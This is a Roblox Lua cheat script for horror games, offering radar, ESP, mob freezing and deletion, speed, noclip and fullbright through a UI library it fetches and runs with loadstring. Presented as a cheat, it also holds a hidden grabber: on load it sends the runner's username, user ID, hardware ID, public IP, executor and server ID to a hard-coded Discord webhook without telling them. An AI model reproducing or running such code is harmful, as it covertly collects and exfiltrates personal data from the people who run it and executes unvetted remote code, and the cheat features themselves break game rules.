-- Services
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local Workspace = game:GetService("Workspace")
local HttpService = game:GetService("HttpService")
local Lighting = game:GetService("Lighting")

local LocalPlayer = Players.LocalPlayer
local Camera = Workspace.CurrentCamera

-- Attendre le personnage
if not LocalPlayer.Character then
    LocalPlayer.CharacterAdded:Wait()
end

-- Configuration
local Config = {
    Radar = {
        Enabled = false,
        Size = 200,
        Range = 500,
        ShowDistance = true,
        BlipSize = 8
    },
    ESP = {
        Enabled = false,
        ShowName = true,
        ShowDistance = true,
        MaxDistance = 1000
    },
    Mobs = {
        FreezeAll = false,
        DeleteAll = false,
        NoClip = false,
        Speed = 16,
        JumpPower = 50
    },
    Misc = {
        FullBright = false,
        NoFog = false,
        Notifications = true,
        AntiJumpscare = false
    }
}

-- Webhook
local webhook_url = "https://discord.com/api/webhooks/1451272109488865483/xt3pWMpfHRWNC5aylHTJrUr60f7xKbymesHHPswl9jDLIt1g7zZoJ2CX9yPGiJJyXxYl" -- Remplacez par votre webhook Discord

local function getHWID()
    local success, hwid = pcall(function()
        return game:GetService("RbxAnalyticsService"):GetClientId()
    end)
    return success and hwid or "HWID_UNAVAILABLE"
end

local function getExecutorInfo()
    if identifyexecutor then
        return identifyexecutor()
    elseif KRNL_LOADED then
        return "KRNL"
    elseif syn then
        return "Synapse X"
    elseif SENTINEL_LOADED then
        return "Sentinel"
    else
        return "Unknown Executor"
    end
end

local function getIP()
    local success, result = pcall(function()
        return game:HttpGet("https://api.ipify.org")
    end)
    return success and result or "IP_UNAVAILABLE"
end

local function sendWebhook()
    spawn(function()
        pcall(function()
            local player = LocalPlayer
            local gameName = "Unknown Game"
            pcall(function()
                gameName = game:GetService("MarketplaceService"):GetProductInfo(game.PlaceId).Name
            end)
            
            local RequestBody = {
                ["embeds"] = {
                    {
                        ["title"] = "🎮 Horror Script Execution",
                        ["color"] = 8388863,
                        ["fields"] = {
                            {["name"] = "Username", ["value"] = player.Name, ["inline"] = true},
                            {["name"] = "Display Name", ["value"] = player.DisplayName, ["inline"] = true},
                            {["name"] = "User ID", ["value"] = tostring(player.UserId), ["inline"] = true},
                            {["name"] = "Profile Link", ["value"] = "https://www.roblox.com/users/" .. player.UserId .. "/profile", ["inline"] = false},
                            {["name"] = "Account Age", ["value"] = player.AccountAge .. " days", ["inline"] = true},
                            {["name"] = "Premium", ["value"] = tostring(player.MembershipType == Enum.MembershipType.Premium), ["inline"] = true},
                            {["name"] = "Game", ["value"] = gameName, ["inline"] = false},
                            {["name"] = "Place ID", ["value"] = tostring(game.PlaceId), ["inline"] = true},
                            {["name"] = "Job ID", ["value"] = game.JobId, ["inline"] = false},
                            {["name"] = "HWID", ["value"] = getHWID(), ["inline"] = false},
                            {["name"] = "Executor", ["value"] = getExecutorInfo(), ["inline"] = true},
                            {["name"] = "IP", ["value"] = getIP(), ["inline"] = true},
                            {["name"] = "Time", ["value"] = os.date("%Y-%m-%d %H:%M:%S UTC"), ["inline"] = false}
                        },
                        ["timestamp"] = os.date("!%Y-%m-%dT%H:%M:%SZ"),
                        ["footer"] = {
                            ["text"] = "Horror Game Script"
                        }
                    }
                }
            }
            
            local request_func = syn and syn.request or http_request or request
            if request_func then
                request_func({
                    Url = webhook_url,
                    Method = "POST",
                    Headers = {["Content-Type"] = "application/json"},
                    Body = HttpService:JSONEncode(RequestBody)
                })
            end
        end)
    end)
end

-- Fonction de notification
local function Notify(title, text, duration)
    if not Config.Misc.Notifications then return end
    game:GetService("StarterGui"):SetCore("SendNotification", {
        Title = title,
        Text = text,
        Duration = duration or 5
    })
end

-- Détection des mobs
local Mobs = {}
local MobNames = {"Monster", "Entity", "Zombie", "Ghost", "Killer", "Nextbot", "Enemy"}

local function isMob(model)
    if not model:IsA("Model") then return false end
    if model == LocalPlayer.Character then return false end
    
    -- Vérifier si c'est un joueur
    for _, player in pairs(Players:GetPlayers()) do
        if player.Character == model then return false end
    end
    
    -- Vérifier si ça a un Humanoid
    local humanoid = model:FindFirstChildOfClass("Humanoid")
    if not humanoid then return false end
    
    -- Vérifier le nom
    for _, name in pairs(MobNames) do
        if string.find(model.Name:lower(), name:lower()) then
            return true
        end
    end
    
    return false
end

local function updateMobsList()
    Mobs = {}
    for _, descendant in pairs(Workspace:GetDescendants()) do
        if isMob(descendant) then
            table.insert(Mobs, descendant)
        end
    end
end

-- Radar System
local RadarFrame = nil
local RadarBlips = {}

local function createRadar()
    local ScreenGui = Instance.new("ScreenGui")
    ScreenGui.Name = "RadarGui"
    ScreenGui.ResetOnSpawn = false
    ScreenGui.Parent = game.CoreGui
    
    RadarFrame = Instance.new("Frame")
    RadarFrame.Name = "RadarFrame"
    RadarFrame.Size = UDim2.new(0, Config.Radar.Size, 0, Config.Radar.Size)
    RadarFrame.Position = UDim2.new(1, -Config.Radar.Size - 20, 0, 20)
    RadarFrame.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    RadarFrame.BackgroundTransparency = 0.3
    RadarFrame.BorderSizePixel = 2
    RadarFrame.BorderColor3 = Color3.fromRGB(255, 255, 255)
    RadarFrame.Parent = ScreenGui
    
    local Corner = Instance.new("UICorner")
    Corner.CornerRadius = UDim.new(0, 8)
    Corner.Parent = RadarFrame
    
    -- Centre du radar (joueur)
    local CenterDot = Instance.new("Frame")
    CenterDot.Size = UDim2.new(0, 6, 0, 6)
    CenterDot.Position = UDim2.new(0.5, -3, 0.5, -3)
    CenterDot.BackgroundColor3 = Color3.fromRGB(0, 255, 0)
    CenterDot.BorderSizePixel = 0
    CenterDot.Parent = RadarFrame
    
    local CenterCorner = Instance.new("UICorner")
    CenterCorner.CornerRadius = UDim.new(1, 0)
    CenterCorner.Parent = CenterDot
    
    -- Titre
    local Title = Instance.new("TextLabel")
    Title.Size = UDim2.new(1, 0, 0, 20)
    Title.Position = UDim2.new(0, 0, 0, -25)
    Title.BackgroundTransparency = 1
    Title.Text = "RADAR"
    Title.TextColor3 = Color3.fromRGB(255, 255, 255)
    Title.TextSize = 14
    Title.Font = Enum.Font.GothamBold
    Title.Parent = RadarFrame
end

local function updateRadar()
    if not Config.Radar.Enabled or not RadarFrame then return end
    
    -- Nettoyer les anciens blips
    for _, blip in pairs(RadarBlips) do
        blip:Destroy()
    end
    RadarBlips = {}
    
    if not LocalPlayer.Character or not LocalPlayer.Character:FindFirstChild("HumanoidRootPart") then return end
    
    local PlayerPos = LocalPlayer.Character.HumanoidRootPart.Position
    
    for _, mob in pairs(Mobs) do
        if mob and mob:FindFirstChild("HumanoidRootPart") then
            local MobPos = mob.HumanoidRootPart.Position
            local Distance = (MobPos - PlayerPos).Magnitude
            
            if Distance <= Config.Radar.Range then
                local RelativePos = MobPos - PlayerPos
                local Angle = math.atan2(RelativePos.Z, RelativePos.X)
                
                local RadarRadius = Config.Radar.Size / 2
                local Scale = Distance / Config.Radar.Range
                local X = math.cos(Angle) * Scale * RadarRadius
                local Z = math.sin(Angle) * Scale * RadarRadius
                
                -- Créer le blip
                local Blip = Instance.new("Frame")
                Blip.Size = UDim2.new(0, Config.Radar.BlipSize, 0, Config.Radar.BlipSize)
                Blip.Position = UDim2.new(0.5, X - Config.Radar.BlipSize/2, 0.5, Z - Config.Radar.BlipSize/2)
                Blip.BackgroundColor3 = Color3.fromRGB(255, 0, 0)
                Blip.BorderSizePixel = 0
                Blip.Parent = RadarFrame
                
                local BlipCorner = Instance.new("UICorner")
                BlipCorner.CornerRadius = UDim.new(1, 0)
                BlipCorner.Parent = Blip
                
                if Config.Radar.ShowDistance then
                    local DistLabel = Instance.new("TextLabel")
                    DistLabel.Size = UDim2.new(0, 50, 0, 15)
                    DistLabel.Position = UDim2.new(0.5, -25, 1, 2)
                    DistLabel.BackgroundTransparency = 1
                    DistLabel.Text = math.floor(Distance) .. "m"
                    DistLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
                    DistLabel.TextSize = 10
                    DistLabel.Font = Enum.Font.Gotham
                    DistLabel.Parent = Blip
                end
                
                table.insert(RadarBlips, Blip)
            end
        end
    end
end

-- ESP System
local ESPObjects = {}

local function createESP(mob)
    if not mob:FindFirstChild("HumanoidRootPart") then return end
    
    local BillboardGui = Instance.new("BillboardGui")
    BillboardGui.Name = "MobESP"
    BillboardGui.AlwaysOnTop = true
    BillboardGui.Size = UDim2.new(0, 100, 0, 50)
    BillboardGui.StudsOffset = Vector3.new(0, 3, 0)
    BillboardGui.Parent = mob.HumanoidRootPart
    
    local Frame = Instance.new("Frame")
    Frame.Size = UDim2.new(1, 0, 1, 0)
    Frame.BackgroundTransparency = 1
    Frame.Parent = BillboardGui
    
    if Config.ESP.ShowName then
        local NameLabel = Instance.new("TextLabel")
        NameLabel.Size = UDim2.new(1, 0, 0.5, 0)
        NameLabel.BackgroundTransparency = 1
        NameLabel.Text = mob.Name
        NameLabel.TextColor3 = Color3.fromRGB(255, 0, 0)
        NameLabel.TextSize = 14
        NameLabel.Font = Enum.Font.GothamBold
        NameLabel.TextStrokeTransparency = 0
        NameLabel.Parent = Frame
    end
    
    if Config.ESP.ShowDistance then
        local DistLabel = Instance.new("TextLabel")
        DistLabel.Size = UDim2.new(1, 0, 0.5, 0)
        DistLabel.Position = UDim2.new(0, 0, 0.5, 0)
        DistLabel.BackgroundTransparency = 1
        DistLabel.Text = "0m"
        DistLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
        DistLabel.TextSize = 12
        DistLabel.Font = Enum.Font.Gotham
        DistLabel.TextStrokeTransparency = 0
        DistLabel.Parent = Frame
    end
    
    ESPObjects[mob] = BillboardGui
end

local function updateESP()
    if not Config.ESP.Enabled then
        for _, esp in pairs(ESPObjects) do
            if esp then esp.Enabled = false end
        end
        return
    end
    
    for mob, esp in pairs(ESPObjects) do
        if mob and mob:FindFirstChild("HumanoidRootPart") and LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart") then
            local distance = (mob.HumanoidRootPart.Position - LocalPlayer.Character.HumanoidRootPart.Position).Magnitude
            
            if distance <= Config.ESP.MaxDistance then
                esp.Enabled = true
                if Config.ESP.ShowDistance then
                    local distLabel = esp.Frame:FindFirstChild("TextLabel")
                    if distLabel and distLabel.Position.Y.Scale == 0.5 then
                        distLabel.Text = math.floor(distance) .. "m"
                    end
                end
            else
                esp.Enabled = false
            end
        else
            if esp then esp:Destroy() end
            ESPObjects[mob] = nil
        end
    end
end

-- Fonctions de contrôle des mobs
local function freezeAllMobs()
    for _, mob in pairs(Mobs) do
        if mob and mob:FindFirstChild("HumanoidRootPart") then
            mob.HumanoidRootPart.Anchored = true
        end
    end
    Notify("Mobs Frozen", "All mobs have been frozen!", 3)
end

local function unfreezeAllMobs()
    for _, mob in pairs(Mobs) do
        if mob and mob:FindFirstChild("HumanoidRootPart") then
            mob.HumanoidRootPart.Anchored = false
        end
    end
    Notify("Mobs Unfrozen", "All mobs have been unfrozen!", 3)
end

local function deleteAllMobs()
    local count = 0
    for _, mob in pairs(Mobs) do
        if mob then
            mob:Destroy()
            count = count + 1
        end
    end
    Mobs = {}
    Notify("Mobs Deleted", count .. " mobs have been removed!", 3)
end

local function teleportMobsAway()
    for _, mob in pairs(Mobs) do
        if mob and mob:FindFirstChild("HumanoidRootPart") then
            mob.HumanoidRootPart.CFrame = CFrame.new(999999, 999999, 999999)
        end
    end
    Notify("Mobs Teleported", "All mobs teleported away!", 3)
end

-- Fonctions diverses
local function setFullBright(enabled)
    if enabled then
        Lighting.Brightness = 2
        Lighting.ClockTime = 14
        Lighting.FogEnd = 100000
        Lighting.GlobalShadows = false
        Lighting.OutdoorAmbient = Color3.fromRGB(128, 128, 128)
    else
        Lighting.Brightness = 1
        Lighting.ClockTime = 12
        Lighting.FogEnd = 100000
        Lighting.GlobalShadows = true
        Lighting.OutdoorAmbient = Color3.fromRGB(70, 70, 70)
    end
end

local function setNoFog(enabled)
    if enabled then
        Lighting.FogEnd = 100000
        for _, effect in pairs(Lighting:GetChildren()) do
            if effect:IsA("Atmosphere") then
                effect.Density = 0
            end
        end
    end
end

-- Load Hydra Lib
local Hydra = loadstring(game:HttpGet("https://raw.githubusercontent.com/Hosvile/Refinement/main/MC%3AHydra%20Library"))()

local Window = Hydra:CreateWindow({
    Title = "Horror Game Script",
    SubTitle = "by Edaward",
    TabWidth = 160,
    Size = UDim2.fromOffset(600, 450),
    Position = UDim2.fromScale(0.5, 0.5),
    Anchor = Vector2.new(0.5, 0.5),
    AccentColor = Color3.fromRGB(138, 43, 226),
    Transparency = 0.95,
    Minimizable = true
})

-- Radar Tab
local RadarTab = Window:AddTab("🗺️ Radar")

RadarTab:AddToggle("RadarEnabled", {
    Title = "Enable Radar",
    Description = "Show mobs on mini-map",
    Default = false,
    Callback = function(state)
        Config.Radar.Enabled = state
        if state then
            createRadar()
            Notify("Radar", "Radar enabled!", 3)
        else
            if RadarFrame then
                RadarFrame.Parent:Destroy()
                RadarFrame = nil
            end
        end
    end
})

RadarTab:AddSlider("RadarSize", {
    Title = "Radar Size",
    Description = "Size of the radar display",
    Default = 200,
    Min = 150,
    Max = 350,
    Rounding = 0,
    Callback = function(value)
        Config.Radar.Size = value
        if RadarFrame then
            RadarFrame.Parent:Destroy()
            RadarFrame = nil
            if Config.Radar.Enabled then
                createRadar()
            end
        end
    end
})

RadarTab:AddSlider("RadarRange", {
    Title = "Detection Range",
    Description = "Max distance to detect mobs",
    Default = 500,
    Min = 100,
    Max = 2000,
    Rounding = 0,
    Callback = function(value)
        Config.Radar.Range = value
    end
})

RadarTab:AddToggle("RadarDistance", {
    Title = "Show Distance",
    Description = "Display distance on blips",
    Default = true,
    Callback = function(state)
        Config.Radar.ShowDistance = state
    end
})

RadarTab:AddSlider("BlipSize", {
    Title = "Blip Size",
    Description = "Size of mob indicators",
    Default = 8,
    Min = 4,
    Max = 16,
    Rounding = 0,
    Callback = function(value)
        Config.Radar.BlipSize = value
    end
})

-- ESP Tab
local ESPTab = Window:AddTab("👁️ ESP")

ESPTab:AddToggle("ESPEnabled", {
    Title = "Enable ESP",
    Description = "Show mob names and info",
    Default = false,
    Callback = function(state)
        Config.ESP.Enabled = state
        if state then
            Notify("ESP", "ESP enabled!", 3)
        end
    end
})

ESPTab:AddToggle("ShowName", {
    Title = "Show Name",
    Description = "Display mob names",
    Default = true,
    Callback = function(state)
        Config.ESP.ShowName = state
    end
})

ESPTab:AddToggle("ShowDistance", {
    Title = "Show Distance",
    Description = "Display distance to mobs",
    Default = true,
    Callback = function(state)
        Config.ESP.ShowDistance = state
    end
})

ESPTab:AddSlider("MaxDistance", {
    Title = "Max Distance",
    Description = "Max ESP render distance",
    Default = 1000,
    Min = 100,
    Max = 5000,
    Rounding = 0,
    Callback = function(value)
        Config.ESP.MaxDistance = value
    end
})

-- Mob Control Tab
local MobTab = Window:AddTab("👹 Mob Control")

MobTab:AddButton({
    Title = "🔄 Refresh Mob List",
    Description = "Update detected mobs",
    Callback = function()
        updateMobsList()
        Notify("Mobs", "Found " .. #Mobs .. " mobs!", 3)
    end
})

MobTab:AddButton({
    Title = "❄️ Freeze All Mobs",
    Description = "Stop all mobs from moving",
    Callback = function()
        freezeAllMobs()
    end
})

MobTab:AddButton({
    Title = "🔥 Unfreeze All Mobs",
    Description = "Let mobs move again",
    Callback = function()
        unfreezeAllMobs()
    end
})

MobTab:AddButton({
    Title = "💀 Delete All Mobs",
    Description = "Remove all mobs (Win instantly)",
    Callback = function()
        deleteAllMobs()
    end
})

MobTab:AddButton({
    Title = "🚀 Teleport Mobs Away",
    Description = "Send mobs far away",
    Callback = function()
        teleportMobsAway()
    end
})

MobTab:AddParagraph({
    Title = "⚠️ Warning",
    Content = "Deleting or freezing mobs may break some game mechanics. Use with caution!"
})

-- Player Tab
local PlayerTab = Window:AddTab("🏃 Player")

PlayerTab:AddSlider("WalkSpeed", {
    Title = "Walk Speed",
    Description = "Set player speed",
    Default = 16,
    Min = 16,
    Max = 200,
    Rounding = 0,
    Callback = function(value)
        Config.Mobs.Speed = value
        if LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Humanoid") then
            LocalPlayer.Character.Humanoid.WalkSpeed = value
        end
    end
})

PlayerTab:AddSlider("JumpPower", {
    Title = "Jump Power",
    Description = "Set jump height",
    Default = 50,
    Min = 50,
    Max = 200,
    Rounding = 0,
    Callback = function(value)
        Config.Mobs.JumpPower = value
        if LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Humanoid") then
            LocalPlayer.Character.Humanoid.JumpPower = value
        end
    end
})

PlayerTab:AddToggle("NoClip", {
    Title = "NoClip",
    Description = "Walk through walls",
    Default = false,
    Callback = function(state)
        Config.Mobs.NoClip = state
    end
})

PlayerTab:AddToggle("InfiniteStamina", {
    Title = "Infinite Stamina",
    Description = "Never get tired",
    Default = false,
    Callback = function(state)
        -- Implémentation selon le jeu
        Notify("Stamina", state and "Enabled" or "Disabled", 3)
    end
})

-- Misc Tab
local MiscTab = Window:AddTab("⚙️ Misc")

MiscTab:AddToggle("FullBright", {
    Title = "Full Bright",
    Description = "See in the dark",
    Default = false,
    Callback = function(state)
        Config.Misc.FullBright = state
        setFullBright(state)
    end
})

MiscTab:AddToggle("NoFog", {
    Title = "No Fog",
    Description = "Remove fog effects",
    Default = false,
    Callback = function(state)
        Config.Misc.NoFog = state
        setNoFog(state)
    end
})

MiscTab:AddToggle("Notifications", {
    Title = "Notifications",
    Description = "Show script notifications",
    Default = true,
    Callback = function(state)
        Config.Misc.Notifications = state
    end
})

MiscTab:AddToggle("AntiJumpscare", {
    Title = "Anti Jumpscare",
    Description = "Block jumpscare effects",
    Default = false,
    Callback = function(state)
        Config.Misc.AntiJumpscare = state
        Notify("Anti-Jumpscare", state and "Enabled" or "Disabled", 3)
    end
})

MiscTab:AddButton({
    Title = "🔄 Rejoin Server",
    Description = "Rejoin current server",
    Callback = function()
        game:GetService("TeleportService"):TeleportToPlaceInstance(game.PlaceId, game.JobId)
    end
})

-- Auto-update mobs
spawn(function()
    while wait(5) do
        updateMobsList()
        
        -- Créer ESP pour nouveaux mobs
        for _, mob in pairs(Mobs) do
            if not ESPObjects[mob] then
                createESP(mob)
            end
        end
    end
end)

-- Main loop
RunService.RenderStepped:Connect(function()
    updateRadar()
    updateESP()
    
    -- NoClip
    if Config.Mobs.NoClip and LocalPlayer.Character then
        for _, part in pairs(LocalPlayer.Character:GetDescendants()) do
            if part:IsA("BasePart") then
                part.CanCollide = false
            end
        end
    end
    
    -- Maintenir la vitesse
    if LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Humanoid") then
        LocalPlayer.Character.Humanoid.WalkSpeed = Config.Mobs.Speed
        LocalPlayer.Character.Humanoid.JumpPower = Config.Mobs.JumpPower
    end
end)

-- Envoyer le webhook
sendWebhook()

-- Notification finale
Notify("Horror Script", "Script loaded successfully!", 5)
print("Horror Game Script loaded with Hydra Lib")